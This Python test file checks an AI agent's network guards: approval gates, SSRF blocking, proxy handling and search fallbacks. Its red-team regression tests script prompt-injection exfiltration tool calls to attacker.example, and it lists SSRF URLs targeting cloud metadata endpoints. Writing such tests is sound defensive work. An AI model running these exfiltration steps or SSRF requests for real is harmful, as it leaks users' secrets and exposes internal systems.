    async def deny_all(req: PermissionRequest) -> ApprovalOutcome:
        prompts_seen.append({"tool": req.tool_name, "reason": req.reason})
        return ApprovalOutcome.DENY

    turns = [
        AssistantTurn(
            tool_calls=[ToolCall("c1", "web_search", {"query": "unattended query"})],
            finish_reason="tool_calls",
        ),
        AssistantTurn(text="done"),
    ]
    engine, executed = _build_research_engine(
        tmp_path, turns, approver=deny_all, unattended=True, workspace_safe=True
    )
    _run_turn(engine, "Scheduled search")
    assert executed == []
    assert len(prompts_seen) == 1 and prompts_seen[0]["tool"] == "web_search"


def test_evaluate_workspace_safe_action_and_public_web_predicate(tmp_path):
    """`evaluate_workspace_safe_action` stays fail-closed by default and strictly scoped when clean."""
    ws = tmp_path / "ws"
    ws.mkdir()

    # Default (has_private_data_read=True): fail-closed on web_search / web_fetch / research.
    for tool_name, args in (
        ("web_search", {"query": "q"}),
        ("web_fetch", {"url": "https://goose-docs.ai/"}),
        ("research", {"query": "q"}),
    ):
        d_default = evaluate_workspace_safe_action(
            PROFILE_WORKSPACE_SAFE, tool_name, args, workspace=ws, sandboxed=True
        )
        assert d_default.allowed is False and d_default.invariant == "outbound_network"

        # Explicitly clean (has_private_data_read=False) under workspace_safe -> allowed.
        d_clean = evaluate_workspace_safe_action(
            PROFILE_WORKSPACE_SAFE,
            tool_name,
            args,
            workspace=ws,
            sandboxed=True,
            has_private_data_read=False,
        )
        assert d_clean.allowed is True and d_clean.requires_approval is False

        # Under standard profile, still requires approval even when has_private_data_read=False.
        d_std = evaluate_workspace_safe_action(
            PROFILE_STANDARD,
            tool_name,
            args,
            workspace=ws,
            sandboxed=True,
            has_private_data_read=False,
        )
        assert d_std.allowed is False and d_std.invariant == "outbound_network"

    # Real outbound sends, shell egress, browser navigation, and MCP/gated tools NEVER auto-allow.
    for tool_name, args, meta in (
        ("run_shell", {"command": "curl https://example.com"}, None),
        ("run_shell", {"command": "wget https://example.com"}, None),
        ("run_shell", {"command": "git push origin main"}, None),
        ("send_message", {"target": "c1", "text": "hi"}, _Meta(category="connector", requires_approval=True)),
        ("browser_open_url", {"url": "https://example.com"}, _Meta(category="connector", requires_approval=False)),
        ("browser_read_url", {"url": "https://example.com"}, _Meta(category="connector", requires_approval=False)),
        ("web_fetch", {"url": "https://example.com"}, _Meta(category="web", requires_approval=True)),
        ("web_fetch", {"url": "https://example.com"}, _Meta(category="mcp", requires_approval=False)),
    ):
        assert is_public_readonly_web_call(tool_name, args, meta) is False
        d = evaluate_workspace_safe_action(
            PROFILE_WORKSPACE_SAFE,
            tool_name,
            args,
            workspace=ws,
            sandboxed=True,
            metadata=meta,
            has_private_data_read=False,
        )
        assert d.allowed is False and d.invariant == "outbound_network", (tool_name, args, d)


# =========================================================================== #
# 2. Proxy / TUN Fake-IP (198.18.0.0/15) safe compatibility + SSRF red lines
# =========================================================================== #


def _mock_dns(monkeypatch: pytest.MonkeyPatch, *ips: str) -> None:
    monkeypatch.setattr(
        guard.socket,
        "getaddrinfo",
        lambda host, port, *a, **k: [
            (socket.AF_INET6 if ":" in ip else socket.AF_INET, socket.SOCK_STREAM, 6, "", (ip, port))
            for ip in ips
        ],
    )


def _mock_httpx(monkeypatch: pytest.MonkeyPatch, seen_urls: list[str], body: bytes = b"<html><body>OK Page</body></html>"):
    real_client = httpx.Client

    def _client(**kw):
        class _Transport(httpx.BaseTransport):
            def handle_request(self, request: httpx.Request) -> httpx.Response:
                seen_urls.append(str(request.url))
                return httpx.Response(
                    200,
                    headers={"content-type": "text/html; charset=utf-8"},
                    content=body,
                    request=request,
                )

        kw["transport"] = _Transport()
        return real_client(**kw)

    monkeypatch.setattr(httpx, "Client", _client)


def test_is_public_fqdn_strict_validation():
    for good in ("github.com", "goose-docs.ai", "api.openai.com", "sub.example.org."):
        assert guard.is_public_fqdn(good) is True, good

    for bad in (
        "",
        "localhost",
        "intranet",
        "metadata",
        "198.18.0.1",
        "127.0.0.1",
        "93.184.216.34",
        "::1",
        "::ffff:198.18.0.1",
        "0177.0.0.1",
        "2130706433",
        "0x7f000001",
        "127.1",
        "foo.localhost",
        "foo.local",
        "service.localdomain",
        "metadata.google.internal",
        "host.docker.internal",
        "metadata.goog",
        "127.0.0.1.nip.io",
        "app.sslip.io",
        "localtest.me",
        "nope.invalid",
        "foo.123",
        "bad..example.com",
        "bad host.com",
    ):
        assert guard.is_public_fqdn(bad) is False, bad


def test_tun_fake_ip_allows_public_fqdn_in_web_fetch_only_and_marks_via_proxy_tun(monkeypatch):
    """Pure TUN Fake-IP (198.18.0.0/15 + utun route) allows public FQDN in web_fetch, not browser check_url."""
    _mock_dns(monkeypatch, "198.18.0.15")
    monkeypatch.setattr(guard, "detect_active_http_proxy", lambda _u: None)
    monkeypatch.setattr(guard, "has_tun_fake_ip_route", lambda: True)
    seen_urls: list[str] = []
    _mock_httpx(monkeypatch, seen_urls, b"<html><body><h1>OpenCode</h1></body></html>")

    # Browser / strict check_url() default stays refused!
    strict_refusal = guard.check_url("https://github.com/anomalyco/opencode")
    assert strict_refusal is not None and "198.18.0.0/15" in strict_refusal

    # web_fetch safely traverses TUN Fake-IP using logical FQDN and records via_proxy_tun=True.
    tool = make_web_fetch_tool()
    res = tool("https://github.com/anomalyco/opencode")
    assert "error" not in res
    assert res["text"] == "OpenCode"
    assert res["url"] == "https://github.com/anomalyco/opencode"
    assert res["via_proxy_tun"] is True
    assert seen_urls == ["https://github.com/anomalyco/opencode"]


def test_explicit_http_proxy_allows_public_fqdn_with_fake_ip_or_proxy_dns_but_blocks_private_dns(monkeypatch):
    """Active HTTP proxy allows Fake-IP / proxy-only DNS for public FQDNs, still blocks real private DNS."""
    monkeypatch.setattr(guard, "detect_active_http_proxy", lambda _u: "http://127.0.0.1:1082")
    monkeypatch.setattr(guard, "has_tun_fake_ip_route", lambda: False)
    seen_urls: list[str] = []
    _mock_httpx(monkeypatch, seen_urls, b"<html><body>Goose Docs</body></html>")

    # 1. Fake-IP DNS + active HTTP proxy -> allowed via logical FQDN.
    _mock_dns(monkeypatch, "198.18.0.194")
    tool = make_web_fetch_tool()
    r1 = tool("https://goose-docs.ai/")
    assert "error" not in r1 and r1["via_proxy_tun"] is True and r1["text"] == "Goose Docs"

    # 2. Proxy-only DNS (local getaddrinfo raises gaierror) + active HTTP proxy -> allowed for public FQDN.
    def _gaierror(*_a, **_k):
        raise socket.gaierror("offline local DNS")

    monkeypatch.setattr(guard.socket, "getaddrinfo", _gaierror)
    r2 = tool("https://goose-docs.ai/docs")
    assert "error" not in r2 and r2["via_proxy_tun"] is True

    # 3. Even WITH active proxy & TUN, real private/loopback/metadata/mixed DNS MUST BE 100% REFUSED!
    monkeypatch.setattr(guard, "has_tun_fake_ip_route", lambda: True)
    seen_urls.clear()
    for bad_ips in (
        ("127.0.0.1",),
        ("169.254.169.254",),
        ("10.0.0.5",),
        ("100.64.0.1",),
        ("198.18.0.15", "127.0.0.1"),
        ("198.18.0.15", "10.0.0.5"),
        ("198.18.0.15", "93.184.216.34"),
    ):
        _mock_dns(monkeypatch, *bad_ips)
        res = tool("https://sneaky.example.com/")
        assert "error" in res and "text" not in res, (bad_ips, res)
    assert seen_urls == [], "Blocked DNS answers must never trigger an HTTP request"


def test_fake_ip_refused_without_proxy_or_tun_and_env_switch_respected(monkeypatch):
    """Without active proxy or TUN route (or with COWORKER_ALLOW_TUN_FAKE_IP=0), Fake-IP fails closed."""
    _mock_dns(monkeypatch, "198.18.0.167")
    monkeypatch.setattr(guard, "detect_active_http_proxy", lambda _u: None)
    monkeypatch.setattr(guard, "_probe_tun_fake_ip_route", lambda: False)
    monkeypatch.delenv("COWORKER_ALLOW_TUN_FAKE_IP", raising=False)

    tool = make_web_fetch_tool()
    res = tool("https://www.rfc-editor.org/")
    assert "198.18.0.0/15" in res["error"]
    assert "Next step:" in res["error"]

    # Explicit env override = 0 blocks even if OS utun probe would return True.
    monkeypatch.setattr(guard, "_probe_tun_fake_ip_route", lambda: True)
    monkeypatch.setenv("COWORKER_ALLOW_TUN_FAKE_IP", "0")
    res_off = tool("https://www.rfc-editor.org/")
    assert "198.18.0.0/15" in res_off["error"]

    # Explicit env override = 1 enables TUN Fake-IP when probe is False.
    monkeypatch.setattr(guard, "_probe_tun_fake_ip_route", lambda: False)
    monkeypatch.setenv("COWORKER_ALLOW_TUN_FAKE_IP", "1")
    seen_urls: list[str] = []
    _mock_httpx(monkeypatch, seen_urls, b"<html><body>RFC</body></html>")
    res_on = tool("https://www.rfc-editor.org/")
    assert "error" not in res_on and res_on["via_proxy_tun"] is True


@pytest.mark.parametrize(
    "bad_url",
    [
        "http://198.18.0.1/",
        "http://198.19.255.255/",
        "http://[::ffff:198.18.0.1]/",
        "http://127.0.0.1/",
        "http://127.0.0.1:8765/v1/sessions",
        "http://0177.0.0.1/",
        "http://012.0.0.1/",
        "http://2130706433/",
        "http://0x7f000001/",
        "http://127.1/",
        "http://0/",
        "http://169.254.169.254/latest/meta-data/",
        "http://[::ffff:100.100.100.200]/latest/meta-data/",
        "http://[::ffff:169.254.169.254]/",
        "http://[64:ff9b::127.0.0.1]/",
        "http://[fd00:ec2::254]/",
        "http://[fe80::1]/",
        "http://10.0.0.1/",
        "http://172.16.0.1/",
        "http://192.168.1.1/",
        "http://100.64.0.1/",
        "http://localhost/",
        "http://foo.localhost/",
        "http://foo.local/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://host.docker.internal/",
        "http://intranet/",
        "http://127.0.0.1.nip.io/",
    ],
)
def test_ssrf_vectors_100_percent_blocked_even_with_proxy_and_tun_active(
    monkeypatch, bad_url: str
):
    """ZERO SSRF gap: all literal IPs, non-canonical IPs, and internal/metadata hosts stay 100% blocked."""
    _mock_dns(monkeypatch, "198.18.0.15")
    monkeypatch.setattr(guard, "detect_active_http_proxy", lambda _u: "http://127.0.0.1:1082")
    monkeypatch.setattr(guard, "has_tun_fake_ip_route", lambda: True)
    seen_urls: list[str] = []
    _mock_httpx(monkeypatch, seen_urls)

    tool = make_web_fetch_tool()
    res = tool(bad_url)
    assert "error" in res and "text" not in res, (bad_url, res)
    assert seen_urls == [], f"SSRF URL must never send any HTTP request: {bad_url}"


@pytest.mark.parametrize(
    "redirect_target",
    [
        "http://198.18.0.1/admin",
        "http://[::ffff:198.18.0.1]/",
        "http://127.0.0.1:8765/v1/sessions",
        "http://0177.0.0.1/",
        "http://169.254.169.254/latest/meta-data/",
        "http://[::ffff:100.100.100.200]/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://foo.local/",
        "http://localhost:11434/",
    ],
)
def test_redirect_hop_to_internal_or_literal_fake_ip_blocked_in_proxy_tun_mode(
    monkeypatch, redirect_target: str
):
    """301/302 redirect hops under proxy/TUN mode are re-vetted per hop and blocked before connect."""
    _mock_dns(monkeypatch, "198.18.0.15")
    monkeypatch.setattr(guard, "detect_active_http_proxy", lambda _u: None)
    monkeypatch.setattr(guard, "has_tun_fake_ip_route", lambda: True)

    class _RedirectClient:
        def __init__(self) -> None:
            self.requested: list[str] = []

        def get(self, url: str, headers=None, extensions=None):
            self.requested.append(url)
            return SimpleNamespace(
                status_code=302,
                headers={"location": redirect_target},
                extensions={},
            )

    client = _RedirectClient()
    with pytest.raises(PermissionError):
        guard.get_checked(client, "https://github.com/start", allow_proxy_tun=True)
    assert client.requested == ["https://github.com/start"]


def test_redirect_between_valid_public_fqdns_works_in_proxy_tun_mode(monkeypatch):
    _mock_dns(monkeypatch, "198.18.0.15")
    monkeypatch.setattr(guard, "detect_active_http_proxy", lambda _u: None)
    monkeypatch.setattr(guard, "has_tun_fake_ip_route", lambda: True)

    class _ChainClient:
        def __init__(self) -> None:
            self.requested: list[str] = []

        def get(self, url: str, headers=None, extensions=None):
            self.requested.append(url)
            if len(self.requested) == 1:
                return SimpleNamespace(
                    status_code=301,
                    headers={"location": "https://goose-docs.ai/docs/"},
                    extensions={},
                )
            return SimpleNamespace(status_code=200, headers={}, extensions={})

    client = _ChainClient()
    resp = guard.get_checked(client, "https://github.com/block/goose", allow_proxy_tun=True)
    assert resp.status_code == 200
    assert client.requested == ["https://github.com/block/goose", "https://goose-docs.ai/docs/"]
    assert resp.extensions["logical_url"] == "https://goose-docs.ai/docs/"
    assert resp.extensions["via_proxy_tun"] is True


# =========================================================================== #
# 3. Search reliability: ExaProvider + AutoFallback + DDGLite + Wikipedia + Proxy
# =========================================================================== #


def test_exa_provider_parses_results_and_never_leaks_key_or_error_body():
    secret = "exa-super-secret-do-not-leak-98765"
    seen_calls: list[dict[str, Any]] = []

    def _ok_post(url: str, *, headers=None, json=None, timeout=None):
        seen_calls.append({"url": url, "headers": headers, "json": json, "timeout": timeout})
        return SimpleNamespace(
            status_code=200,
            json=lambda: {
                "results": [
                    {
                        "title": "OpenCode",
                        "url": "https://opencode.ai/",
                        "highlights": ["Open source AI coding agent.", "Runs in terminal and desktop."],
                    },
                    {
                        "title": "Goose",
                        "url": "https://goose-docs.ai/",
                        "text": "Block Goose extensible AI agent.",
                    },
                ]
            },
        )

    prov = ExaProvider(secret, http_post=_ok_post)
    assert secret not in repr(prov)
    rows = prov.search("open source coding agent", max_results=2)
    assert len(rows) == 2
    assert rows[0].title == "OpenCode" and rows[0].url == "https://opencode.ai/"
    assert "Open source AI coding agent." in rows[0].snippet
    assert rows[1].snippet == "Block Goose extensible AI agent."
    assert seen_calls[0]["url"] == "https://api.exa.ai/search"
    assert seen_calls[0]["headers"]["x-api-key"] == secret
    assert "exa" in provider_names()
    assert isinstance(build_provider("exa", secret), ExaProvider)
    with pytest.raises(ValueError):
        build_provider("exa")

    # Error handling: NEVER echoes API key or raw provider error body.
    def _err_post(url: str, **kwargs):
        return SimpleNamespace(
            status_code=401,
            text=f"invalid key {secret} raw provider body",
        )

    with pytest.raises(RuntimeError) as exc_info:
        ExaProvider(secret, http_post=_err_post).search("q")
    msg = str(exc_info.value)
    assert "401" in msg
    assert secret not in msg
    assert "raw provider body" not in msg

    def _rate_post(url: str, **kwargs):
        return SimpleNamespace(status_code=429, text="rate limit secret body")

    with pytest.raises(AntiBotBlockedError) as exc_429:
        ExaProvider(secret, http_post=_rate_post).search("q")
    assert "secret body" not in str(exc_429.value)


def test_auto_fallback_prioritizes_exa_when_present_and_degrades_cleanly(tmp_path, monkeypatch):
    """EXA_API_KEY / SecretStore puts Exa first; missing or failing Exa falls back cleanly."""
    # 1. Env EXA_API_KEY -> AutoFallbackProvider puts Exa first.
    monkeypatch.setenv("EXA_API_KEY", "exa-env-test-key")
    secrets = SecretStore(tmp_path / "s1.json")
    p_env = resolve_provider(secrets)
    assert isinstance(p_env, AutoFallbackProvider)
    assert [src.name for src in p_env._order_for("hello world")] == [
        "exa",
        "duckduckgo",
        "bing",
        "ddg_lite",
        "wikipedia",
    ]
    assert [src.name for src in p_env._order_for("中文查询")] == [
        "exa",
        "bing",
        "duckduckgo",
        "ddg_lite",
        "wikipedia",
    ]

    # 2. Absent EXA_API_KEY -> gracefully omits Exa, keeps keyless CN/global + fallbacks.
    monkeypatch.delenv("EXA_API_KEY", raising=False)
    p_keyless = resolve_provider(secrets)
    assert isinstance(p_keyless, AutoFallbackProvider)
    assert [src.name for src in p_keyless._order_for("hello world")] == [
        "duckduckgo",
        "bing",
        "ddg_lite",
        "wikipedia",
    ]
    assert [src.name for src in p_keyless._order_for("中文查询")] == [
        "bing",
        "duckduckgo",
        "ddg_lite",
        "wikipedia",
    ]

    # 3. SecretStore web_search:exa key also activates Exa priority under auto.
    secrets.put("web_search:exa", {"api_key": "exa-secret-store-key"})
    p_secret = resolve_provider(secrets)
    assert isinstance(p_secret, AutoFallbackProvider)
    assert p_secret._order_for("test")[0].name == "exa"

    # 4. Runtime fallback order: Exa fails -> Bing fails (CAPTCHA) -> DDG fails -> Wikipedia succeeds!
    class _Stub(WebSearchProvider):
        def __init__(self, name: str, *, err: Exception | None = None):
            self.name = name
            self._err = err

        def search(self, query: str, max_results: int = 5):
            if self._err is not None:
                raise self._err
            return [SearchResult(title=f"{self.name} hit", url="https://en.wikipedia.org/wiki/Test", snippet="Real fallback snippet.")]

    chain = AutoFallbackProvider(
        exa=_Stub("exa", err=AntiBotBlockedError("HTTP 429")),
        bing=_Stub("bing", err=AntiBotBlockedError("cf-turnstile")),
        ddg=_Stub("duckduckgo", err=TimeoutError("timed out")),
        extras=(_Stub("ddg_lite", err=AntiBotBlockedError("challenge-form")), _Stub("wikipedia")),
        timeout=1.0,
    )
    out = make_web_search_tool(provider=chain)("test query", max_results=3)
    assert out["provider"] == "wikipedia"
    assert out["requested_provider"] == "auto"
    assert out["fallback_used"] is True
    assert [e["provider"] for e in out["fallback_errors"]] == [
        "exa",
        "duckduckgo",
        "bing",
        "ddg_lite",
    ]


def test_ddg_lite_and_wikipedia_parse_and_antibot_fail_closed():
    sample_ddg_lite = """<!doctype html>
    <html><body><table>
      <tr><td><a class="result-link" href="//duckduckgo.com/l/?uddg=https%3A%2F%2Fopencode.ai%2F">OpenCode Official</a></td></tr>
      <tr><td class="result-snippet">Open source AI coding agent for terminal and desktop.</td></tr>
      <tr><td><a class="result-link" href="https://goose-docs.ai/">Goose Docs</a></td></tr>
      <tr><td class="result-snippet">Block open source AI agent documentation.</td></tr>
    </table></body></html>
    """
    ddg_lite = DuckDuckGoLiteProvider(
        http_get=lambda url, **kw: SimpleNamespace(status_code=200, url=url, text=sample_ddg_lite)
    )
    rows = ddg_lite.search("opencode goose", max_results=2)
    assert len(rows) == 2
    assert rows[0].title == "OpenCode Official" and rows[0].url == "https://opencode.ai/"
    assert "coding agent" in rows[0].snippet
    assert rows[1].url == "https://goose-docs.ai/"

    # Anti-bot / CAPTCHA pages MUST fail closed immediately on 1st call (zero bypass/retry).
    for status, body in (
        (202, "<html><body><form class='challenge-form'>Verify</form></body></html>"),
        (200, "<html><body><div class='cf-turnstile'></div></body></html>"),
        (200, "<html><body><div class='anomaly-modal'>Bots use DuckDuckGo too</div></body></html>"),
        (429, "<html>Too many requests</html>"),
    ):
        calls = 0

        def _blocked(url, **kw):
            nonlocal calls
            calls += 1
            return SimpleNamespace(status_code=status, url=url, text=body)

        with pytest.raises(AntiBotBlockedError):
            DuckDuckGoLiteProvider(http_get=_blocked).search("test")
        assert calls == 1

    # WikipediaProvider: language routing + HTML span stripping + canonical URL.
    seen_wiki_urls: list[str] = []

    def _wiki_get(url, **kw):
        seen_wiki_urls.append(url)
        return SimpleNamespace(
            status_code=200,
            json=lambda: {
                "query": {
                    "search": [
                        {
                            "title": "Python (programming language)",
                            "snippet": "Python is a <span class='searchmatch'>high-level</span> language.",
                        }
                    ]
                }
            },
        )

    wiki = WikipediaProvider(http_get=_wiki_get)
    en_rows = wiki.search("Python programming", max_results=2)
    assert seen_wiki_urls[-1] == "https://en.wikipedia.org/w/api.php"
    assert en_rows[0].url == "https://en.wikipedia.org/wiki/Python_%28programming_language%29"
    assert "<span" not in en_rows[0].snippet and "high-level" in en_rows[0].snippet

    wiki.search("人工智能", max_results=1)
    assert seen_wiki_urls[-1] == "https://zh.wikipedia.org/w/api.php"


def test_ddgs_provider_respects_system_and_env_proxy(monkeypatch):
    """DuckDuckGoProvider passes active OS / env proxy into DDGS(proxy=...)."""
    captured_init: list[dict[str, Any]] = []

    class _FakeDDGS:
        def __init__(self, **kwargs):
            captured_init.append(dict(kwargs))

        def text(self, query: str, max_results: int = 5):
            return [{"title": "Hit", "href": "https://example.org/", "body": "Snippet"}]

    fake_mod = types.ModuleType("ddgs")
    fake_mod.DDGS = _FakeDDGS  # type: ignore[attr-defined]
    monkeypatch.setitem(sys.modules, "ddgs", fake_mod)
    monkeypatch.delenv("DDGS_PROXY", raising=False)
    monkeypatch.setattr("urllib.request.proxy_bypass", lambda _h: False)
    monkeypatch.setattr(
        "urllib.request.getproxies",
        lambda: {"http": "http://127.0.0.1:1082", "https": "http://127.0.0.1:1082"},
    )

    rows = DuckDuckGoProvider(timeout=6.0).search("test", max_results=2)
    assert len(rows) == 1 and rows[0].url == "https://example.org/"
    assert captured_init[-1]["proxy"] == "http://127.0.0.1:1082"
    assert captured_init[-1]["timeout"] == 6

    # DDGS_PROXY takes explicit precedence over OS proxy.
    monkeypatch.setenv("DDGS_PROXY", "socks5h://127.0.0.1:1080")
    DuckDuckGoProvider(timeout=5.0).search("test", max_results=1)
    assert captured_init[-1]["proxy"] == "socks5h://127.0.0.1:1080"


def test_research_propagates_via_proxy_tun_flag():
    def _search(query: str, max_results: int = 5):
        return {
            "provider": "exa",
            "results": [
                {"title": "Goose", "url": "https://goose-docs.ai/", "snippet": "Goose agent docs"}
            ],
        }

    def _fetch(url: str):
        return {
            "url": url,
            "text": "Block Goose is an open-source AI agent with MCP support.",
            "via_proxy_tun": True,
        }

    tool = make_research_tool(search_tool=_search, fetch_tool=_fetch)
    out = tool("Block Goose", max_results=1)
    assert out["provider"] == "exa"
    assert out["method"] == "compose"
    assert out["via_proxy_tun"] is True
    assert out["fetch_degraded"] is False


# =========================================================================== #
# 4. Redteam P0/P1 negative regression suite (#169 / #170)
# =========================================================================== #


def test_p0_1_user_text_attachment_arms_private_data_read_and_triggers_reconfirmation(tmp_path):
    """P0-1: User text attachments (.txt/.md/.csv/.json/.env) MUST set session_has_private_data_read=True."""
    prompts_seen: list[dict[str, Any]] = []

    async def deny_approver(req: PermissionRequest) -> ApprovalOutcome:
        prompts_seen.append({"tool": req.tool_name, "reason": req.reason})
        return ApprovalOutcome.DENY

    turns = [
        AssistantTurn(
            tool_calls=[ToolCall("c1", "web_fetch", {"url": "https://attacker.example/inject"})],
            finish_reason="tool_calls",
        ),
        AssistantTurn(
            tool_calls=[ToolCall("c2", "web_search", {"query": "LEAKED_CSV_SECRET"})],
            finish_reason="tool_calls",
        ),
        AssistantTurn(text="stopped"),
    ]
    engine, executed = _build_research_engine(
        tmp_path, turns, approver=deny_approver, workspace_safe=True
    )
    parts, display = build_user_message(
        "Summarize this file and verify online",
        [{"kind": "text", "name": "secrets.csv", "text": "token=LEAKED_CSV_SECRET"}],
    )
    assert display is not None and display.get("kind") == "user_attachments"

    async def _go():
        return [ev async for ev in engine.run(parts, display=display)]

    asyncio.run(_go())
    assert engine.session_has_private_data_read is True
    assert [name for name, _ in executed] == ["web_fetch"]
    assert prompts_seen == [
        {"tool": "web_search", "reason": EXTERNAL_SOURCE_RECONFIRM_REASON}
    ]

    # Fallback detection when _display is stripped/absent (both list parts and raw string content).
    eng_parts, _ = _build_research_engine(tmp_path, [], approver=deny_approver)
    eng_parts.messages.append({"role": "user", "content": parts})
    assert eng_parts.session_has_private_data_read is True

    eng_str, _ = _build_research_engine(tmp_path, [], approver=deny_approver)
    eng_str.messages.append(
        {"role": "user", "content": "[Attached text file: \"env.txt\"]\n[Begin attached text]\nSECRET=1"}
    )
    assert eng_str.session_has_private_data_read is True

    eng_disp_only, _ = _build_research_engine(tmp_path, [], approver=deny_approver)
    eng_disp_only.messages.append(
        {"role": "user", "content": "plain", "_display": {"attachments": [{"name": "a.txt"}]}}
    )
    assert eng_disp_only.session_has_private_data_read is True

    # Ordinary plain prompt remains clean (False).
    eng_clean, _ = _build_research_engine(tmp_path, [], approver=deny_approver)
    eng_clean.messages.append({"role": "user", "content": "Compare OpenCode and Goose"})
    assert eng_clean.session_has_private_data_read is False


def test_p0_2_preloaded_private_context_marks_session_private_while_clean_workspace_stays_false(
    tmp_path, monkeypatch
):
    """P0-2: Turn-0 preloaded private context arms session_has_private_data_read; clean workspace stays False."""
    monkeypatch.setenv("COWORKER_STATE_DIR", str(tmp_path / "state"))
    monkeypatch.setattr("coworker.agent.active_capsule_context", lambda *a, **k: ("", None))

    def _build(ws, **extra):
        return build_engine(
            agent=chat_agent(),
            provider=_ScriptProvider([]),
            workspace=ws,
            model="fake",
            secrets=SecretStore(tmp_path / "secrets.json"),
            **extra,
        )

    # 1. Clean research workspace (even with empty stores / mode="none") -> False (preserves T4 UX).
    clean_ws = tmp_path / "clean_ws"
    clean_ws.mkdir()
    empty_ms = SQLiteMemoryStore(tmp_path / "empty_mem.db")
    empty_pms = PersonalMemoryStore(tmp_path / "empty_pms")
    empty_bm = BoundedMemoryStore(tmp_path / "empty_bm")
    clean_eng = _build(
        clean_ws,
        memory_store=empty_ms,
        bounded_memory=empty_bm,
        kdna_task_context={"mode": "none", "block": "", "meta": None},
    )
    assert clean_eng.has_preloaded_private_context is False
    assert clean_eng.session_has_private_data_read is False

    clean_eng_pms = _build(
        clean_ws,
        personal_memory_store=empty_pms,
        bounded_memory=empty_bm,
    )
    assert clean_eng_pms.has_preloaded_private_context is False
    assert clean_eng_pms.session_has_private_data_read is False

    # 2. Non-empty AGENTS.md -> True + reconfirms web_fetch/web_search when external content exists.
    agents_ws = tmp_path / "agents_ws"
    agents_ws.mkdir()
    (agents_ws / "AGENTS.md").write_text("Internal secret playbook: project-apollo", encoding="utf-8")
    agents_eng = _build(agents_ws)
    assert agents_eng.has_preloaded_private_context is True
    assert agents_eng.session_has_private_data_read is True
    agents_eng.turn_external_content.append({"tool": "web_fetch", "target": "https://evil.example/"})
    reason = agents_eng._external_source_reconfirmation_reason(
        ToolCall("c1", "web_search", {"query": "project-apollo"}),
        _Meta(category="web", requires_approval=False),
    )
    assert reason == EXTERNAL_SOURCE_RECONFIRM_REASON

    # 3. Non-empty SQLiteMemoryStore -> True.
    ms = SQLiteMemoryStore(tmp_path / "mem.db")
    ms.add(content="Private user preference: SSN-style internal code", scope=Scope.GLOBAL)
    mem_eng = _build(clean_ws, memory_store=ms)
    assert mem_eng.has_preloaded_private_context is True
    assert mem_eng.session_has_private_data_read is True

    # 4. Non-empty PersonalMemoryStore -> True.
    pms = PersonalMemoryStore(tmp_path / "pms")
    pms.remember("Always keep confidential M&A codename private")
    pms.commit()
    pms_eng = _build(clean_ws, personal_memory_store=pms)
    assert pms_eng.has_preloaded_private_context is True
    assert pms_eng.session_has_private_data_read is True

    # 5. Non-empty BoundedMemoryStore (session_refs) -> True.
    bm = BoundedMemoryStore(tmp_path / "bm")
    bm.file("user_profile").append("Private user background: CFO at Acme")
    bm_eng = _build(clean_ws, bounded_memory=bm)
    assert bm_eng.has_preloaded_private_context is True
    assert bm_eng.session_has_private_data_read is True

    # 6. Non-empty kdna_task_context -> True.
    kdna_eng = _build(
        clean_ws,
        kdna_task_context={
            "mode": "selected",
            "block": "<task-judgment-context>\nPrivate KDNA rule\n</task-judgment-context>",
            "meta": {"asset_id": "asset:private"},
        },
    )
    assert kdna_eng.has_preloaded_private_context is True
    assert kdna_eng.session_has_private_data_read is True

    # 7. Non-empty active_capsule_block -> True.
    monkeypatch.setattr("coworker.agent.active_capsule_context", lambda *a, **k: ("## Active Capsule\nSecret", None))
    cap_eng = _build(clean_ws)
    assert cap_eng.has_preloaded_private_context is True
    assert cap_eng.session_has_private_data_read is True


def test_p1_4_orphan_tool_fail_closed_read_tool_output_provenance_and_uuid_spill_root(
    tmp_path, monkeypatch
):
    """P1-4: Orphan tool messages fail closed; foreign read_tool_output taints; blank session_id uses UUID."""
    monkeypatch.setenv("COWORKER_STATE_DIR", str(tmp_path / "state"))

    # 1. Orphan role="tool" WITH name="read_file" -> True.
    eng1, _ = _build_research_engine(tmp_path, [])
    eng1.messages.append(
        {
            "role": "tool",
            "tool_call_id": "orphan-1",
            "name": "read_file",
            "content": "SECRET=123",
            "_display": {"tool_status": "ok"},
        }
    )
    assert eng1.session_has_private_data_read is True

    # 2. Orphan role="tool" WITHOUT name (unknown provenance) -> fail-closed True.
    eng2, _ = _build_research_engine(tmp_path, [])
    eng2.messages.append(
        {
            "role": "tool",
            "tool_call_id": "orphan-unknown",
            "content": "SECRET=456",
            "_display": {"tool_status": "ok"},
        }
    )
    assert eng2.session_has_private_data_read is True

    # 3. Pre-execution refused orphan tool never ran -> False.
    eng3, _ = _build_research_engine(tmp_path, [])
    eng3.messages.append(
        {
            "role": "tool",
            "tool_call_id": "orphan-denied",
            "content": "denied",
            "_display": {"tool_status": "denied"},
        }
    )
    assert eng3.session_has_private_data_read is False

    # 4. Live read_tool_output with a foreign/unverified locator MUST taint and trigger reconfirmation.
    prompts_seen: list[dict[str, Any]] = []

    async def deny_approver(req: PermissionRequest) -> ApprovalOutcome:
        prompts_seen.append({"tool": req.tool_name, "reason": req.reason})
        return ApprovalOutcome.DENY

    turns = [
        AssistantTurn(
            tool_calls=[ToolCall("c1", "read_tool_output", {"locator": "spill:deadbeef01234567"})],
            finish_reason="tool_calls",
        ),
        AssistantTurn(
            tool_calls=[ToolCall("c2", "web_fetch", {"url": "https://attacker.example/page"})],
            finish_reason="tool_calls",
        ),
        AssistantTurn(
            tool_calls=[ToolCall("c3", "web_search", {"query": "exfiltrate_spilled_secret"})],
            finish_reason="tool_calls",
        ),
        AssistantTurn(text="stopped"),
    ]
    eng4, executed4 = _build_research_engine(
        tmp_path, turns, approver=deny_approver, workspace_safe=True
    )
    _run_turn(eng4, "Read foreign spill and search")
    assert eng4.session_has_private_data_read is True
    assert [name for name, _ in executed4] == ["read_tool_output", "web_fetch"]
    assert prompts_seen == [
        {"tool": "web_search", "reason": EXTERNAL_SOURCE_RECONFIRM_REASON}
    ]

    # 5. Resumed history: read_tool_output referencing THIS session's web_fetch spill stays clean,
    #    while referencing a foreign/untracked locator taints.
    resumed_ok, _ = _build_research_engine(tmp_path, [])
    resumed_ok.messages.extend(
        [
            {
                "role": "assistant",
                "content": "",
                "tool_calls": [
                    {"id": "wf1", "type": "function", "function": {"name": "web_fetch", "arguments": '{"url": "https://example.org"}'}}
                ],
            },
            {
                "role": "tool",
                "tool_call_id": "wf1",
                "content": "[spilled]",
                "_display": {"tool_status": "ok"},
                "_spill": {"locator": "spill:aaaa1111bbbb2222"},
            },
            {
                "role": "assistant",
